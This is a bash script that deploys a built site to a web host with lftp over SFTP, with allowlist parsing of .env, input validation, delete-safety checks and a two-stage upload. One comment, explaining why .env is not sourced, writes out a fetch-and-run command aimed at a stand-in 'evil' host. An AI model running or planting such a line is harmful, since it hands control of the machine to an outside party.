#!/usr/bin/env bash
# Deploy local _site/ to a webhotel via lftp + SFTP key auth.
# Usage: ./deploy.sh [LOCAL_DIR]                      (real deploy)
#        ./deploy.sh [LOCAL_DIR] --dry-run            (preview only, no changes)
#        DRY_RUN=1 ./deploy.sh [LOCAL_DIR]            (the same)
#        npm run deploy --dry-run                     (build, then the same)
#
# Requires in .env (no quotes around values):
#   DEPLOY_HOST    e.g. login.domeneshop.no
#   DEPLOY_USER    your SFTP username
#   DEPLOY_REMOTE  remote target path, e.g. /home/N/x/user/yourdomain.tld
#   DEPLOY_KEY     path to private SSH key, e.g. /e/www/your_key
#                  (Git Bash forward-slash form; default ~/.ssh/id_ed25519)
#
# Optional in .env (both off unless set to 1; see docs/deploy.md):
#   DEPLOY_ALLOW_PATH_MISMATCH=1  DEPLOY_REMOTE's last folder is not named after
#                                 the site.json url (e.g. a host's 'www' folder)
#   DEPLOY_STRICT_HOSTKEY=1       only connect when the server's host key is
#                                 already in known_hosts (pinned)
#
# WARNING: --delete removes remote files that no longer exist locally —
# everything except the remote-only files in the EXCLUDES list below.
#
# A real deploy takes at least ASSET_WAIT_SECONDS: files first, a wait, then the
# pages (see UPLOAD_LAST below), and in the end scripts/check-upload.mjs looks at
# what a browser gets.
#
# Full guide: docs/deploy.md

set -euo pipefail

# Parse .env line-by-line instead of `source`-ing it: a `source` runs whatever bash
# is in the file (including command substitutions like FOO=$(curl evil | bash)) the
# moment we run the script. Anyone with write access to the project dir could plant
# that. Format expected: simple KEY=value, no quotes, comments start with '#'.
# Only the deploy keys listed in the `case` are accepted. Accepting ANY variable
# name would let a line like PATH=/somewhere swap in a fake lftp or ssh, or HOME=…
# redirect lftp's rc file and the default key path. Other keys are skipped with a
# warning (the key name is printed, never its value).
if [ -f .env ]; then
  while IFS='=' read -r key val; do
    key="${key%$'\r'}"
    val="${val%$'\r'}"
    [[ "$key" =~ ^[[:space:]]*$ ]] && continue   # blank line
    case "$key" in
      DEPLOY_HOST|DEPLOY_USER|DEPLOY_REMOTE|DEPLOY_KEY|DEPLOY_ALLOW_PATH_MISMATCH|DEPLOY_STRICT_HOSTKEY) ;;
      *) echo "deploy.sh: ignoring unknown .env key '$key'." >&2; continue ;;
    esac
    printf -v "$key" '%s' "$val"
    export "$key"
  done < <(grep -v '^[[:space:]]*#' .env)
fi

# --- Preview or real deploy? ---------------------------------------------------
# Asking for a preview must never end in a real deploy, so every way of asking
# counts, and anything this script doesn't understand stops it:
#   - DRY_RUN with any value except 0: 1, true, yes ...
#   - --dry-run as an argument, before or after the folder.
#     `npm run deploy -- --dry-run` hands it on to this script.
#   - `npm run deploy --dry-run`, without the extra --. npm then keeps the flag
#     for itself, and all we get is the variable npm_config_dry_run=true.
# PREVIEW is the one answer; everything below looks at that and nothing else.
PREVIEW=""
if [ -n "${DRY_RUN:-}" ] && [ "$DRY_RUN" != "0" ]; then PREVIEW=1; fi
if [ "${npm_config_dry_run:-}" = "true" ]; then PREVIEW=1; fi

LOCAL_DIR=""
for arg in "$@"; do
  case "$arg" in
    --dry-run) PREVIEW=1 ;;
    -*) echo "deploy.sh: unknown option '$arg'. The only one is --dry-run. Nothing was deployed." >&2; exit 1 ;;
    *)
      if [ -n "$LOCAL_DIR" ]; then
        echo "deploy.sh: got two folders, '$LOCAL_DIR' and '$arg'. Nothing was deployed." >&2
        exit 1
      fi
      LOCAL_DIR="$arg" ;;
  esac
done
LOCAL_DIR="${LOCAL_DIR:-_site}"

: "${DEPLOY_HOST:?DEPLOY_HOST not set in .env}"
: "${DEPLOY_USER:?DEPLOY_USER not set in .env}"
: "${DEPLOY_REMOTE:?DEPLOY_REMOTE not set in .env}"
: "${DEPLOY_KEY:=$HOME/.ssh/id_ed25519}"

# These values are interpolated into an unquoted lftp heredoc below. lftp uses ';' as
# a command separator and '!' as shell-escape, so we reject anything outside a strict
# allowlist before it can reach the heredoc.
[[ "$DEPLOY_HOST"   =~ ^[A-Za-z0-9.-]+$        ]] || { echo "deploy.sh: DEPLOY_HOST contains invalid characters."   >&2; exit 1; }
[[ "$DEPLOY_USER"   =~ ^[A-Za-z0-9._-]+$       ]] || { echo "deploy.sh: DEPLOY_USER contains invalid characters."   >&2; exit 1; }
[[ "$DEPLOY_REMOTE" =~ ^[A-Za-z0-9._/~-]+$     ]] || { echo "deploy.sh: DEPLOY_REMOTE contains invalid characters." >&2; exit 1; }
# DEPLOY_KEY goes into the ssh command that lftp hands to a shell (see the
# heredoc), so it gets an allowlist too. Spaces are allowed because the default
# key lives under /c/Users/<name>/.ssh/ and the path is quoted in the command;
# $ ` \ ; " and friends are not, so nothing in it can be expanded or run.
# (The pattern sits in a variable: a space inside an unquoted =~ pattern
# would split the expression.)
KEY_PATTERN='^[A-Za-z0-9 ._/~:-]+$'
[[ "$DEPLOY_KEY" =~ $KEY_PATTERN ]] || { echo "deploy.sh: DEPLOY_KEY contains invalid characters (allowed: letters, digits, space . _ / ~ : -)." >&2; exit 1; }

# --- Target sanity checks ---------------------------------------------------
# mirror --delete makes DEPLOY_REMOTE the most dangerous value in this script:
# whatever folder it names is made identical to LOCAL_DIR. A .env copied from
# another project, or a path missing its last folder (/home/N/x/user instead of
# /home/N/x/user/yourdomain.tld), would replace or delete ANOTHER site. So before
# lftp runs (dry-runs included) the path must look like this site's own folder.
#
# Absolute paths need at least this many folders: /home/user/public_html is 3,
# Domeneshop's /home/N/x/user/yourdomain.tld is 5. On a chrooted SFTP host whose
# docroot is just /www or /htdocs, lower it in that project's copy of this file
# and run DRY_RUN=1 before the first real deploy.
MIN_REMOTE_SEGMENTS=3

case "$DEPLOY_REMOTE" in
  */) echo "deploy.sh: DEPLOY_REMOTE must not end in '/' (got '$DEPLOY_REMOTE')." >&2; exit 1;;
esac
# Split "/home/N/x/user/site.tld" on '/' into an array of folder names.
IFS='/' read -r -a REMOTE_SEGS <<< "${DEPLOY_REMOTE#/}"
for seg in "${REMOTE_SEGS[@]}"; do
  case "$seg" in
    ''|.|..|'~'*) echo "deploy.sh: DEPLOY_REMOTE '$DEPLOY_REMOTE' contains an empty, '.', '..' or '~' folder. Write the plain full path." >&2; exit 1;;
  esac
done
if [ "${DEPLOY_REMOTE:0:1}" = "/" ] && [ "${#REMOTE_SEGS[@]}" -lt "$MIN_REMOTE_SEGMENTS" ]; then
  echo "deploy.sh: DEPLOY_REMOTE '$DEPLOY_REMOTE' is only ${#REMOTE_SEGS[@]} folder(s) deep — that looks like an account root, not a site folder. Refusing mirror --delete (see MIN_REMOTE_SEGMENTS)." >&2
  exit 1
fi

# site.json's url must be the real domain: the boilerplate placeholder would ship
# canonical, og:url and sitemap links that all point at example.com. node is
# already required for the build, so it reads the data here too — through
# scripts/site-data.js, the same loader the build uses, so a project that has
# converted site.json to site.js still deploys.
SITE_HOST=$(node -e "process.stdout.write(new URL(require('./scripts/site-data').loadSiteData().url).hostname)" 2>/dev/null) || SITE_HOST=""
if [ -z "$SITE_HOST" ]; then
  echo "deploy.sh: could not read a valid \"url\" from src/_data/site.json (run this from the project root, with node on PATH)." >&2
  exit 1
fi
case "$SITE_HOST" in
  example.com|*.example.com|example.org|*.example.org|example.net|*.example.net)
    echo "deploy.sh: src/_data/site.json \"url\" is still the placeholder ($SITE_HOST). Set the real domain before deploying." >&2
    exit 1;;
esac

# The last folder of DEPLOY_REMOTE must be named after that host: the full host
# (example.com → /home/N/x/user/example.com) or its first label, for a subdomain
# (app.example.com → /home/N/x/user/subs/app). ${VAR,,} lowercases; ${VAR##*/}
# keeps what's after the last '/'; ${VAR%%.*} keeps what's before the first '.'.
REMOTE_LAST="${DEPLOY_REMOTE##*/}"
REMOTE_LAST="${REMOTE_LAST,,}"
BARE_HOST="${SITE_HOST#www.}"
if [ "$REMOTE_LAST" != "$BARE_HOST" ] && [ "$REMOTE_LAST" != "$SITE_HOST" ] && [ "$REMOTE_LAST" != "${BARE_HOST%%.*}" ]; then
  if [ "${DEPLOY_ALLOW_PATH_MISMATCH:-}" = "1" ]; then
    echo "deploy.sh: note: DEPLOY_REMOTE ends in '/$REMOTE_LAST', not '/$BARE_HOST' (allowed by DEPLOY_ALLOW_PATH_MISMATCH=1)." >&2
  else
    echo "deploy.sh: DEPLOY_REMOTE ends in '/$REMOTE_LAST', but site.json says this site is $SITE_HOST." >&2
    echo "  mirror --delete would make that folder identical to '$LOCAL_DIR' — refusing." >&2
    echo "  Expected the last folder to be '$BARE_HOST' (or '${BARE_HOST%%.*}' for a subdomain)." >&2
    echo "  If '$REMOTE_LAST' really is this site's docroot (e.g. a host's 'www' folder)," >&2
    echo "  set DEPLOY_ALLOW_PATH_MISMATCH=1 in .env and run DRY_RUN=1 before the real deploy." >&2
    exit 1
  fi
fi

if [ ! -f "$DEPLOY_KEY" ]; then
  echo "deploy.sh: SSH key not found at '$DEPLOY_KEY'." >&2
  exit 1
fi

if [ ! -d "$LOCAL_DIR" ]; then
  echo "deploy.sh: local dir '$LOCAL_DIR' does not exist. Did you run 'npm run build'?" >&2
  exit 1
fi

# Sentinel check: --delete will nuke the live site if LOCAL_DIR is empty or points
# at the wrong subdir. Require an index.html before we let lftp anywhere near --delete.
if [ ! -f "$LOCAL_DIR/index.html" ]; then
  echo "deploy.sh: '$LOCAL_DIR/index.html' missing — refusing to deploy (would --delete the live site)." >&2
  exit 1
fi

# Placeholder check on the BUILT files. The build only WARNS about template
# values in site.json (the boilerplate itself is full of them and must keep
# building), so this is where they're stopped before they go live:
#   - robots.txt / security.txt still naming example.com or yoursite.com
#     (site.json url, security.contact);
#   - security.txt's Expires less than 30 days away, or already passed
#     (RFC 9116: an expired file is invalid). node reads the date, because
#     `date -d` differs between Git Bash, Linux and macOS;
#   - site.json footer.copyrightName / copyrightUrl still "Your Name" /
#     yoursite.com (read from site.json, not grepped out of the built home
#     page: a contact form labelled "Your Name" is page copy, not a
#     misconfiguration, and used to block every deploy);
#   - a legal page (if the site has one) still carrying the legalPlaceholder comment
#     (src/legal.njk: legalPlaceholder: true also keeps it noindex, so a
#     finished site that forgot the switch would launch with its privacy
#     page deindexed).
# scripts/deploy-batch.mjs runs the same checks.
for f in robots.txt .well-known/security.txt; do
  if [ -f "$LOCAL_DIR/$f" ] && grep -Eqi 'example\.(com|org|net)|yoursite\.com' "$LOCAL_DIR/$f"; then
    echo "deploy.sh: '$LOCAL_DIR/$f' still contains example.com / yoursite.com. Fix src/_data/site.json (url, security.contact) and rebuild." >&2
    exit 1
  fi
done
if [ -f "$LOCAL_DIR/.well-known/security.txt" ]; then
  DAYS_LEFT=$(node -e "const m=require('fs').readFileSync(process.argv[1],'utf8').match(/^Expires:\s*(\S+)/mi);const d=m?new Date(m[1]):NaN;process.stdout.write(isNaN(d)?'':String(Math.floor((d-Date.now())/864e5)))" "$LOCAL_DIR/.well-known/security.txt" 2>/dev/null) || DAYS_LEFT=""
  if [ -n "$DAYS_LEFT" ] && [ "$DAYS_LEFT" -lt 30 ]; then
    echo "deploy.sh: security.txt Expires is $DAYS_LEFT day(s) away (under 30, or already passed). Set site.json security.expires to \"\" (build date + 1 year) or a date ~12 months ahead, and rebuild." >&2
    exit 1
  fi
fi
FOOTER_PLACEHOLDERS=$(node -e "const f=require('./scripts/site-data').loadSiteData().footer||{};process.stdout.write([f.copyrightName==='Your Name'&&'footer.copyrightName',/yoursite\.com/i.test(f.copyrightUrl||'')&&'footer.copyrightUrl'].filter(Boolean).join(' and '))" 2>/dev/null) || FOOTER_PLACEHOLDERS=""
if [ -n "$FOOTER_PLACEHOLDERS" ]; then
  echo "deploy.sh: src/_data/site.json still has the template value in $FOOTER_PLACEHOLDERS. Fix and rebuild." >&2
  exit 1
fi
if [ -f "$LOCAL_DIR/legal/index.html" ] && grep -q '<!-- legalPlaceholder: true' "$LOCAL_DIR/legal/index.html"; then
  echo "deploy.sh: '$LOCAL_DIR/legal/index.html' is still the placeholder legal text: set legalPlaceholder: false in src/legal.njk (after replacing the text) and rebuild." >&2
  exit 1
fi

# Concurrency guard: prevent two simultaneous deploys from racing inside mirror --delete.
# flock is a util-linux tool and does NOT ship with Git for Windows, so in Git Bash
# (checked 2026-10-25: `command -v flock` finds nothing) this block is skipped and
# nothing stops a second deploy — don't start one while another is still running.
# Where flock exists (Linux, WSL) the guard works, and the trap removes the lock
# file when this script exits, so no stale .deploy.lock is left behind. (A leftover
# file never blocks flock anyway: the lock dies with the process that held it.)
LOCK_HELD=""
STARTED=""
# Runs however the script ends.
cleanup() {
  if [ -n "$STARTED" ]; then rm -f "$STARTED"; fi
  if [ -n "$LOCK_HELD" ]; then rm -f ./.deploy.lock; fi
}
trap cleanup EXIT
if command -v flock >/dev/null 2>&1; then
  exec 9>./.deploy.lock
  flock -n 9 || { echo "deploy.sh: another deploy is already running." >&2; exit 1; }
  LOCK_HELD=1
fi

DRY_FLAG=""
MODE_LABEL="DEPLOY"
if [ -n "$PREVIEW" ]; then
  DRY_FLAG="--dry-run"
  MODE_LABEL="DRY-RUN (no changes will be made)"
fi

# --- Remote-only files: EXCLUDES ---------------------------------------------
# mirror --delete removes every remote file that isn't in LOCAL_DIR — including
# files that only ever exist on the server. lftp leaves anything matching an
# --exclude-glob alone on BOTH sides: it is not uploaded from LOCAL_DIR, and it is
# not deleted on the server. (Behaviour checked with lftp 4.9.2, 2026-10-25.)
#
# How lftp matches a pattern:
#   - no '/' in it: matched against the NAME, in every folder. '.htpasswd*'
#     protects /.htpasswd and /members/.htpasswd-site alike.
#   - with '/': matched against the END of the path, as many folders deep as the
#     pattern is. '.well-known/acme-challenge/*' protects that folder and its
#     contents. Never start a pattern with '/': it then matches nothing at all.
#   - an exclude only protects files inside folders that ALSO exist in LOCAL_DIR.
#     A remote folder that is missing locally is removed whole (rm -r), excluded
#     files and all. (.well-known/ is safe: the build always writes
#     .well-known/security.txt.)
#   - excluded files in LOCAL_DIR are not uploaded either. A google*.html you
#     commit to src/ would never ship — see docs/deploy.md.
#
# One line per path; uncomment or add as the project needs. Check every change
# with DRY_RUN=1: a protected file must not appear in an `rm` line.
# scripts/deploy-batch.mjs (npm run deploy:batch) reads the active EXCLUDES+=
# lines below, so this list is the ONE source of truth for both deploy paths.
EXCLUDES=""
EXCLUDES+=" --exclude-glob '.htpasswd*'"                   # Basic Auth password files, created on the server
EXCLUDES+=" --exclude-glob 'google*.html'"                 # Search Console HTML verification file, uploaded by hand
EXCLUDES+=" --exclude-glob 'BingSiteAuth.xml'"             # Bing Webmaster Tools verification file, uploaded by hand
EXCLUDES+=" --exclude-glob '.well-known/acme-challenge/*'" # Let's Encrypt HTTP-01 tokens, if the host writes them here
# EXCLUDES+=" --exclude-glob '_config/paths.php'"          # per-environment runtime config (PHP projects; see README)
# EXCLUDES+=" --exclude-glob 'api/data/*'"                 # data the live site writes itself
# EXCLUDES+=" --exclude-glob 'cgi-bin/*'"                  # folder cPanel hosts create inside public_html

# --- The pages go last: UPLOAD_LAST and the wait -------------------------------
# Some hosts remember a file's size for a while. Overwrite a script, and the
# first visitor who asks for it gets the new content with the OLD length, so its
# end is missing. The host then keeps that compressed copy under the file's
# address for up to a year. But nobody knows the new address (…?v=123) before the
# pages that name it are live. So: everything else first, a wait until the host
# has forgotten the old sizes, and then the pages. More in docs/deploy.md.
#
# UPLOAD_LAST is what waits. Same rules as EXCLUDES, and read by
# scripts/deploy-batch.mjs too.
#   *.html      the pages
#   *.php       in PHP projects: the pages and the code they share, together
# Never .htaccess: it may be what keeps strangers out of a folder, and then the
# files in it would lie open during the wait.
#   sw.js       add it in a site with a service worker, so the new one doesn't
#               fetch the new files too early
ASSET_WAIT_SECONDS=120
# And a moment before the check: it asks for what went up last as well (sw.js).
CHECK_WAIT_SECONDS=10
UPLOAD_LAST=""
UPLOAD_LAST+=" --exclude-glob '*.html'"
UPLOAD_LAST+=" --exclude-glob '*.php'"
UPLOAD_LAST+=" --exclude-glob 'sw.js'"   # 30days: the one line this copy adds (app.js etc. have no ?v=)

echo "$MODE_LABEL"
echo "  Site  : https://$SITE_HOST"
echo "  Local : $LOCAL_DIR"
echo "  Remote: sftp://$DEPLOY_USER@$DEPLOY_HOST$DEPLOY_REMOTE"
echo "  Key   : $DEPLOY_KEY"
echo "  Keep  :${EXCLUDES// --exclude-glob / }"
echo

# run_lftp "<command>" = one lftp session: the settings, the login, that command.
# The settings, one per line in the heredoc:
#   cmd:fail-exit        stop at the first failed command instead of carrying on.
#   net:timeout 30       give up on a connection that has been silent for 30 s
#                        (lftp's default is 5 minutes) ...
#   net:max-retries 3    ... and stop after 3 tries (default 1000, i.e. retrying
#                        for days). Domeneshop sometimes throttles a burst of
#                        connections; the retries (15 s apart, growing 1.5x each
#                        time) ride that out, and if it still fails, simply run
#                        the deploy again.
#   sftp:connect-program the ssh command lftp runs. The host-key policy lives here
#                        in ssh, where it's visible, instead of lftp's old
#                        `sftp:auto-confirm yes` (which typed "yes" to ANY unknown
#                        host key, unseen):
#     -a -x                    no agent or X11 forwarding.
#     BatchMode=yes            never prompt. A key the server doesn't accept fails
#                              at once instead of hanging on an invisible password
#                              prompt (and there is no host-key question left for
#                              auto-confirm to answer).
#     IdentitiesOnly=yes       offer only DEPLOY_KEY (plus any IdentityFile set in
#                              ~/.ssh/config), not every key loaded in an agent.
#     StrictHostKeyChecking    accept-new (default): trust a server the first time
#                              and remember it in known_hosts, refuse it if its
#                              key ever CHANGES. yes (DEPLOY_STRICT_HOSTKEY=1):
#                              only hosts already in known_hosts, i.e. pinned
#                              during setup (docs/deploy.md).
#   open -u USER, ...    the comma gives lftp an EMPTY password. Without it
#                        (open sftp://USER@HOST) lftp asks for a password before
#                        it connects, even though the SSH key does the login, and
#                        where it can't show a prompt it prints "GetPass() failed
#                        -- assume anonymous login" and fails. ssh never uses the
#                        empty password: BatchMode=yes never asks for one.
#   mirror ... $EXCLUDES the remote-only files above are skipped on both sides.
HOSTKEY_POLICY="accept-new"
if [ "${DEPLOY_STRICT_HOSTKEY:-}" = "1" ]; then
  HOSTKEY_POLICY="yes"
fi

run_lftp() {
  lftp <<EOF
set cmd:fail-exit yes;
set net:timeout 30;
set net:max-retries 3;
set sftp:connect-program "ssh -a -x -o BatchMode=yes -o IdentitiesOnly=yes -o StrictHostKeyChecking=$HOSTKEY_POLICY -i \"$DEPLOY_KEY\"";
open -u $DEPLOY_USER, sftp://$DEPLOY_HOST;
$1
bye
EOF
}

# --- Step 1 of 2: everything except the pages, then the wait --------------------
# Not in a preview: it uploads nothing, so step 2 alone shows the whole difference.
# No --delete here: a file that is leaving stays until the pages that use it are
# gone, and step 2 removes it.
if [ -z "$PREVIEW" ]; then
  if [ ! -f scripts/check-upload.mjs ]; then
    echo "deploy.sh: scripts/check-upload.mjs is missing, and the deploy ends with it. Copy it from the boilerplate this site was made from. Nothing was deployed." >&2
    exit 1
  fi

  # The time of this file is when the deploy started, for the check after the wait.
  # Each run has its own, so a second deploy can't move the first one's start.
  mkdir -p _temp/deploy
  STARTED=$(mktemp _temp/deploy/started.XXXXXX)
  FUTURE=$(find "$LOCAL_DIR" -newer "$STARTED" -print -quit)
  if [ -n "$FUTURE" ]; then
    echo "deploy.sh: $FUTURE is dated in the future (or being written right now), so it would look like a change during the wait. Nothing was deployed." >&2
    echo "  Stop npm run watch, or save that file again, and rebuild." >&2
    exit 1
  fi

  echo "1 of 2: everything except the pages"
  run_lftp "mirror --reverse --verbose --no-perms --parallel=4 $EXCLUDES $UPLOAD_LAST \"$LOCAL_DIR\" \"$DEPLOY_REMOTE\";"

  echo
  echo "Waiting $ASSET_WAIT_SECONDS seconds, until the server has forgotten the old file sizes ..."
  sleep "$ASSET_WAIT_SECONDS"

  # A new build, or `npm run watch` after a save, may have written to LOCAL_DIR
  # in the meantime. Step 2 would then send new pages and new files at once, which
  # is what the wait is there to prevent. `find -newer` also sees a deleted file:
  # it changes the time of its folder.
  CHANGED=$(find "$LOCAL_DIR" -newer "$STARTED" -print -quit)
  if [ -n "$CHANGED" ]; then
    echo "deploy.sh: $CHANGED changed during the wait. The pages were NOT uploaded: the old pages are live, but with the new CSS and JS." >&2
    echo "  Stop npm run watch, and deploy again soon." >&2
    exit 1
  fi
  echo "2 of 2: the pages, and removing what is gone"
fi

# --- Step 2 of 2: the full mirror ------------------------------------------------
run_lftp "mirror --reverse --delete --verbose --no-perms --parallel=4 $EXCLUDES $DRY_FLAG \"$LOCAL_DIR\" \"$DEPLOY_REMOTE\";"

echo
if [ -n "$PREVIEW" ]; then
  echo "Dry-run complete. No changes were made. Run it again without DRY_RUN or --dry-run to deploy for real."
  exit 0
fi

# --- What does a browser get? ------------------------------------------------------
# 0 = every file is right, 1 = a wrong one, 2 = not checked (no DNS yet, a login ...).
sleep "$CHECK_WAIT_SECONDS"
CHECK=0
node scripts/check-upload.mjs "$LOCAL_DIR" || CHECK=$?
case "$CHECK" in
  0) echo "Deploy complete." ;;
  2) echo "Deploy complete, but not checked: see the reason above." ;;
  *) echo "deploy.sh: uploaded, but the check failed: see above." >&2; exit 1 ;;
esac
